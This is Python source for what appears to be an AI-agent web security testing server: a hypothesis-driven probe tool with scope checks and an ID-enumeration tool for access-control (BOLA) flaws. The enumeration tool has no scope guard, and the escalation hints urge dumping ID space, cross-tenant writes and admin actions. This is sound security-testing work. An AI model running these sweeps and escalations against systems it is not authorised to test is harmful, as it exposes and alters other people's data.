    memory_max_age_days: int = 14,
) -> dict:
    """Fire ONE model-grounded hypothesis as a real experiment — the hunt action, not the catalog.

    Every other tool runs a stored artifact→check (coverage floor — fire them freely). This is the
    HUNT: you supply a bet you DERIVED from a model of this target's value flow, the one probe that
    confirms it, and the negative control that would REFUTE it; the tool synthesizes and sends both,
    and files a finding ONLY when confirm fires and refute does not. It rejects, at the door, any bet
    a fingerprint alone could produce (that is floor work) — so a canned check cannot be laundered
    into a hunt finding, and hunt-derived findings stay measurable (tag ``hunt-derived``).

    Args:
        claim: the falsifiable bet in one line — what is broken and why it matters.
        basis: WHY this target's MODEL says this is soft — must reference ownership /
            tenancy / money-gate / role-gradient / workflow, NOT just an artifact's presence.
            A bet whose only basis is "artifact X is exposed" is rejected to the floor.
        probe: the confirming experiment — ``{"method","url" or "path","headers","json_body" or
            "body","as_role"}``. ``path`` is joined to the job target; ``as_role`` omitted = anon.
        confirm: oracle that CONFIRMS on the probe response — one of ``status_not_401_403 |
            status_200 | status_402 | status_403 | status_4xx | body_contains:PATTERN |
            json_has_key:KEY``.
        refute: MANDATORY negative-control oracle (hunt-loop step 5). Applied to ``refute_probe``'s
            response if given, else to the primary response. If it fires, the confirm was benign
            (public/stub/idempotent) → recorded as REFUTED, no finding.
        refute_probe: optional separate negative-control request (same shape as ``probe``) — e.g.
            request a nonexistent id, or the same object anonymously. Strongly preferred: a true
            negative control beats re-reading the same response.
        impact: worst-case one-liner if the bet lands.
        severity: your severity if confirmed (default high). CRIT only when the oracle proves data/
            control, not mere access.
        likelihood: your 0-1 estimate that the dev actually cut the corner HERE. Combined with
            severity into ``priority_score`` (impact × likelihood) — the order to FIRE competing
            bets in (highest first) and, once landed, to REMEDIATE confirmed findings in. Never a
            gate: a low score does not block the fire, it only ranks. Default 0.5.
        force_retest: bypass engagement-memory deduplication when deliberately verifying a prior
            clean/hit after a deploy or with an independent oracle.
        memory_max_age_days: terminal memories older than this are stale and automatically re-run.

    Returns the verdict (confirmed / refuted / not_confirmed / rejected_to_floor) with both probe
    results and the ``priority_score``, and creates a ``hunt-derived`` CONFIRMED finding when
    confirmed. ``rejected_to_floor`` means the bet was canned — re-spend the slot on a
    model-derived one.
    """
    from ...oracle_match import _oracle_matches
    from ...deepscan import _all_hosts_from_job

    job = job_manager.get(job_id)
    if job is None:
        return _err(f"Unknown job_id '{job_id}'.", reason="not_found")

    # -- model-first gate: the target MODEL must exist as data before any hunt fires --------
    if not getattr(job, "_target_model", None):
        return {"ok": True, "verdict": "needs_model", "finding_created": 0,
                "reason": ("no target model set — model-first is the point. Call set_target_model "
                           "first (objects/owners, money-gate, worst outcome), THEN derive this bet "
                           "from it. The floor can run without a model; the HUNT cannot.")}

    # -- discriminator gate: a hunt hypothesis must be falsifiable AND model-grounded ----
    if not claim.strip() or not impact.strip() or not confirm.strip():
        return _err("claim, impact and confirm are required.", reason="bad_request")
    if len(basis.strip()) < _MIN_MODEL_BASIS:
        return _err(
            "basis too thin — state WHY this target's model (ownership / money-gate / "
            "role-gradient / workflow) says this is soft, not a label. A one-word basis is the "
            "fingerprint-lookup this tool exists to refuse.",
            reason="ungrounded_hypothesis",
        )
    if not refute.strip():
        return _err(
            "refute is mandatory — name the negative control that would prove this benign "
            "(hunt-loop step 5). No disconfirmation → not a hunt, a guess.",
            reason="no_negative_control",
        )
    # The regex gate scores basis vocabulary; the judge (opt-in) scores the causal chain,
    # catching a floor artifact laundered by one model word. Degrades to the regex on any
    # LLM failure / when disabled — never load-bearing.
    floor, why = _judge_floor_bet(claim, basis, settings.hunt_judge_client())
    if floor:
        return {"ok": True, "verdict": "rejected_to_floor", "reason": why,
                "claim": claim[:200], "finding_created": 0}

    prio = _priority_score(severity, likelihood)

    # -- synthesize + fire a probe as its role, scope-guarded like the other tools -------
    in_scope = {urlparse(job.target).hostname} | set(_all_hosts_from_job(job))
    allow_any = bool(getattr(settings, "scope_unrestricted", False))

    # Validate the primary request before consulting memory.  A historical record must never
    # become a way to query out-of-scope probe history or bypass today's scope/role checks.
    if not isinstance(probe, dict):
        return _err("probe must be an object", reason="bad_request")
    _hunt_method = str(probe.get("method", "GET")).upper()
    if _hunt_method not in ("GET", "POST", "PUT", "PATCH", "DELETE", "HEAD", "OPTIONS"):
        return _err(f"unsupported method '{_hunt_method}'", reason="bad_request")
    _hunt_endpoint = str(probe.get("url") or (
        job.target.rstrip("/") + "/" + str(probe.get("path", "")).lstrip("/")))
    _hunt_host = urlparse(_hunt_endpoint).hostname
    if not _hunt_host:
        return _err(f"invalid url '{_hunt_endpoint}'", reason="bad_request")
    if _hunt_host not in in_scope and not allow_any:
        return _err(
            f"host '{_hunt_host}' out of job scope — pass an in-scope url/path "
            "(owner-attested hosts only)",
            reason="out_of_scope",
        )
    _hunt_principal, _hunt_role_err = _resolve_role(probe.get("as_role"))
    if _hunt_role_err:
        return _err(_hunt_role_err, reason="unknown_role")
    _hunt_role = [str(probe.get("as_role") or "anonymous")]
    _hunt_request_context = {
        "claim": claim,
        "basis": basis,
        "probe": probe,
        "confirm": confirm,
        "refute": refute,
        "refute_probe": refute_probe or {},
    }
    _hunt_environment = {"target_model": getattr(job, "_target_model", None) or {}}
    _memory_decision = None
    try:
        _memory_store = job_manager.engagement_memory
        if _memory_store is not None:
            _memory_decision = _memory_store.should_retest(
                job_id=job_id,
                vuln_class="hunt",
                endpoint=_hunt_endpoint,
                roles=_hunt_role,
                method=_hunt_method,
                request=_hunt_request_context,
                context=_hunt_environment,
                max_age_days=memory_max_age_days,
            )
            if not force_retest and not _memory_decision["should_retest"]:
                return {
                    "ok": True,
                    "verdict": "already_tested",
                    "finding_created": 0,
                    "priority_score": prio,
                    "memory": _memory_decision,
                    "next": (
                        "Exact hypothesis/probe/context already has a fresh terminal result. "
                        "Use the prior evidence and move to the next hypothesis; pass "
                        "force_retest=true only for deliberate independent verification."
                    ),
                }
    except Exception:
        logger.exception("Could not consult engagement memory for hunt %s", job_id)

    async def _fire(spec: dict):
        if not isinstance(spec, dict):
            return None, "probe must be an object"
        method = str(spec.get("method", "GET")).upper()
        if method not in ("GET", "POST", "PUT", "PATCH", "DELETE", "HEAD", "OPTIONS"):
            return None, f"unsupported method '{method}'"
        url = spec.get("url") or (
            job.target.rstrip("/") + "/" + str(spec.get("path", "")).lstrip("/"))
        host = urlparse(url).hostname
        if not host:
            return None, f"invalid url '{url}'"
        if host not in in_scope and not allow_any:
            return None, (f"host '{host}' out of job scope — pass an in-scope url/path "
                          "(owner-attested hosts only)")
        principal, role_err = _resolve_role(spec.get("as_role"))
        if role_err:
            return None, role_err
        req_headers = {
            "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36",
            "Accept": "application/json, text/html, */*",
            **{str(k): str(v) for k, v in (spec.get("headers") or {}).items()},
        }
        kwargs: dict = {"headers": req_headers, "timeout": 20.0}
        if isinstance(spec.get("json_body"), (dict, list)):
            kwargs["json"] = spec["json_body"]
        elif spec.get("body") is not None:
            kwargs["content"] = str(spec["body"]).encode()
        try:
            resp = await role_manager.request_as(principal, method, url, **kwargs)
        except Exception as exc:
            return None, f"probe send failed: {exc}"
        return resp, None

    resp, err = await _fire(probe)
    if err:
        return _err(err, reason="probe_error")

    confirmed_primary = _oracle_matches(resp, confirm)

    # -- negative control: refute_probe if given, else the refute oracle on the primary --
    refute_status = None
    if refute_probe:
        r_resp, r_err = await _fire(refute_probe)
        if r_err:
            return _err(f"refute probe: {r_err}", reason="refute_probe_error")
        refuted = _oracle_matches(r_resp, refute)
        refute_status = r_resp.status_code
    else:
        refuted = _oracle_matches(resp, refute)

    confirmed = confirmed_primary and not refuted
    verdict = "confirmed" if confirmed else "refuted" if refuted else "not_confirmed"

    # Derive platform-aware escalation_paths on confirmed hits. When a platform is set on the
    # target model (either by the operator or the auto-fingerprint hook), pre-seed the chain so
    # a CONFIRMED finding lands with the next capabilities named — not as a terminal record.
    _model_now = getattr(job, "_target_model", None) or {}
    _platform_slug = _model_now.get("platform") or ""
    _platform_playbook = _PLATFORM_PLAYBOOKS.get(_platform_slug) if _platform_slug else None
    escalation_paths: list[str] = []
    if confirmed and _platform_playbook and _platform_playbook.get("chain"):
        escalation_paths.append(
            f"Platform '{_platform_slug}' chain still open — next hop: "
            f"{_platform_playbook['chain']}"
        )
        escalation_paths.append(
            f"CRIT stop condition: {_platform_playbook['crit_stop']} — do not close this out "
            "as HIGH until observed."
        )
    if confirmed:
        # Model-vocabulary chain hints derived from the basis so a non-platform hunt still gets
        # a chain suggestion (read→write→delete→cross-tenant→admin is the general escalator).
        _basis_lo = basis.lower()
        if "read" in _basis_lo or "get" in probe.get("method", "").lower():
            escalation_paths.append("Confirmed read → try the write variant on the same object "
                                    "(POST/PUT/PATCH/DELETE) with the same missing check.")
        if any(t in _basis_lo for t in ("tenant", "compan", "org")):
            escalation_paths.append("Cross-tenant reach confirmed → enumerate id-space and dump; "
                                    "then attempt a cross-tenant write to escalate to CRIT.")
        if any(t in _basis_lo for t in ("role", "privileg", "admin")):
            escalation_paths.append("Role-adjacent capability → try the admin action from this "
                                    "same session; hit /admin/* and privileged mutations.")

    _memory_record = None
    if job_id:
        _confirmed_severity = Severity.from_str(severity)
        _hunt_probe_result = (
            ProbeResult.CRIT
            if confirmed and _confirmed_severity is Severity.CRITICAL
            else ProbeResult.HIGH
            if confirmed
            else ProbeResult.CLEAN
            if refuted
            else ProbeResult.PARTIAL
        )
        _memory_record = _log_probe(
            job_id, "hunt_hypothesis", "hunt", _hunt_endpoint,
            _hunt_role, _hunt_probe_result, f"{claim[:80]} — {verdict}",
            method=_hunt_method,
            request=_hunt_request_context,
            context=_hunt_environment,
            metadata={
                "claim": claim,
                "basis": basis,
                "impact": impact,
                "confirm": confirm,
                "refute": refute,
                "verdict": verdict,
                "priority_score": prio,
                "unlocks": escalation_paths,
            },
        )

    finding_created = 0
    if confirmed:
        sev = Severity.from_str(severity)
        if sev in (Severity.UNKNOWN, Severity.INFO):
            sev = Severity.HIGH
        finding = Finding(
            scanner="hunt_hypothesis",
            category="business-logic",
            target=job.target,
            host=urlparse(str(resp.request.url)).hostname or "",
            endpoint=str(resp.request.url),
            name=f"[Hunt] {claim.strip()[:110]}",
            description=(
                f"Model basis: {basis}\n\n"
                f"Probe: {resp.request.method} {resp.request.url} → HTTP {resp.status_code} "
                f"(confirm oracle: {confirm})\n"
                f"Negative control ({'separate probe → HTTP %s' % refute_status if refute_probe else 'primary response'}, "
                f"refute oracle: {refute}) → did not fire.\n\n"
                f"Impact: {impact}\n\n"
                f"Response snippet:\n{(resp.text or '')[:500]}"
            ),
            severity=sev,
            cvss=sev.baseline_cvss,
            tags=["hunt-derived", "model-grounded", "hypothesis-confirmed",
                  severity.strip().lower(), f"prio:{prio}"],
            remediation=(
                "Enforce the missing check this bet exposed (object-ownership / payment-gate / "
                "role boundary), then review adjacent flows sharing the same value model."
            ),
            raw={
                "template-id": "hunt-hypothesis",
                "claim": claim,
                "model_basis": basis,
                "confirm_oracle": confirm,
                "refute_oracle": refute,
                "probe_status": resp.status_code,
                "refute_status": refute_status,
                "impact": impact,
                "likelihood": likelihood,
                "priority_score": prio,
                "target_model": _model_now or None,
                "platform_playbook": _platform_playbook,
                "escalation_paths": escalation_paths,
            },
            oracle_type=OracleType.DIFFERENTIAL if refute_probe else OracleType.CONTENT,
            finding_status=FindingStatus.CONFIRMED,
            escalation_paths=escalation_paths,
        )
        job.results.append(ScannerResult(
            scanner="hunt_hypothesis", category="business-logic",
            status=ScannerStatus.DONE, findings=[finding],
            summary=f"hunt-confirmed: {claim.strip()[:80]}",
        ))
        finding_created = 1

    return {
        "ok": True,
        "verdict": verdict,
        "priority_score": prio,
        "confirm": {"oracle": confirm, "matched": confirmed_primary,
                    "status": resp.status_code, "url": str(resp.request.url)},
        "refute": {"oracle": refute, "fired": refuted,
                   "via": "refute_probe" if refute_probe else "primary_response",
                   "status": refute_status},
        "finding_created": finding_created,
        "tagged": "hunt-derived" if finding_created else None,
        "memory": _memory_record,
        "escalation_paths": escalation_paths if confirmed else [],
        "next": (
            "Confirmed — a finding is a new capability: what does it now let you REACH? Chain the "
            "next hypothesis off it (read→write→delete→cross-tenant→admin)."
            + (f" Platform '{_platform_slug}' chain still open: {_platform_playbook['chain']}"
               if confirmed and _platform_playbook and _platform_playbook.get("chain") else "")
            if confirmed else
            "Refuted — the negative control fired; the confirm was benign. Kill this bet, sharpen "
            "the model, form the next one." if refuted else
            "Confirm oracle did not fire. Wrong probe, or the check holds here — reshape the bet."
        ),
    }
@mcp.tool()
async def enumerate_objects(
    endpoint_template: str,
    start_id: int = 1,
    count: int = 50,
    method: str = "GET",
    session_cookie: str | None = None,
    body_template: str | None = None,
) -> dict:
    """Sweep numeric IDs on a specific endpoint and return all unique responses.

    endpoint_template: URL with {id} placeholder, e.g. https://api.example.com/orders/{id}
    start_id: first ID to try
    count: how many IDs to sweep (max 200)
    method: HTTP method (GET/POST/PUT/PATCH)
    session_cookie: optional Cookie header value to send (authenticated sweep)
    body_template: optional JSON body with {id} placeholder for POST/PUT

    Returns:
    - unique_objects: distinct objects (different response bodies)
    - access_denied: IDs that got 401/403 (baseline for comparison)
    - not_found: IDs that got 404
    Differential oracle: if authenticated IDs 1-10 return 200 but unauthenticated
    get them too → confirmed BOLA.
    """
    import httpx as _httpx

    count = min(count, 200)
    hdrs = {
        "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36",
        "Accept": "application/json, text/html, */*",
    }
    if session_cookie:
        hdrs["Cookie"] = session_cookie

    objects = []
    denied = []
    not_found = []
    errors = []
    seen_sigs: dict[str, int] = {}  # body_sig → first id seen

    def _sig(content: bytes) -> str:
        import hashlib
        return hashlib.md5(content).hexdigest()

    async with _httpx.AsyncClient(follow_redirects=False, timeout=8.0, verify=False) as client:  # noqa: S501
        for i in range(start_id, start_id + count):
            url = endpoint_template.replace("{id}", str(i))
            body_data = None
            if body_template:
                body_data = body_template.replace("{id}", str(i))

            try:
                if method.upper() in ("GET", "DELETE") and not body_data:
                    r = await client.request(method.upper(), url, headers=hdrs, timeout=8.0)
                else:
                    req_hdrs = {**hdrs, "Content-Type": "application/json"}
                    r = await client.request(method.upper(), url, headers=req_hdrs,
                                             content=(body_data or "{}").encode(), timeout=8.0)
            except Exception as exc:
                errors.append({"id": i, "error": str(exc)})
                continue

            if r.status_code in (401, 403):
                denied.append(i)
            elif r.status_code == 404:
                not_found.append(i)
            elif r.status_code < 300:
                sig = _sig(r.content)
                is_new = sig not in seen_sigs
                seen_sigs[sig] = i
                objects.append({
                    "id": i,
                    "url": url,
                    "status": r.status_code,
                    "body_len": len(r.content),
                    "body_sig": sig,
                    "unique_body": is_new,
                    "snippet": r.text[:300],
                })

    unique_bodies = len(set(o["body_sig"] for o in objects))
    bola_confirmed = len(objects) >= 3 and unique_bodies >= 2 and not denied

    return {
        "ok": True,
        "template": endpoint_template,
        "range": f"{start_id}–{start_id + count - 1}",
        "method": method,
        "authenticated": bool(session_cookie),
        "found": len(objects),
        "unique_bodies": unique_bodies,
        "denied": len(denied),
        "not_found": len(not_found),
        "bola_confirmed": bola_confirmed,
        "verdict": "CRIT" if bola_confirmed else ("HIGH" if objects and unique_bodies >= 2 else "ok"),
        "objects": objects[:50],
        "denied_ids": denied[:20],
        "finding": (
            f"[CRIT] BOLA confirmed on {endpoint_template} — "
            f"{len(objects)} objects accessible, {unique_bodies} unique bodies, no auth required"
        ) if bola_confirmed else None,
    }
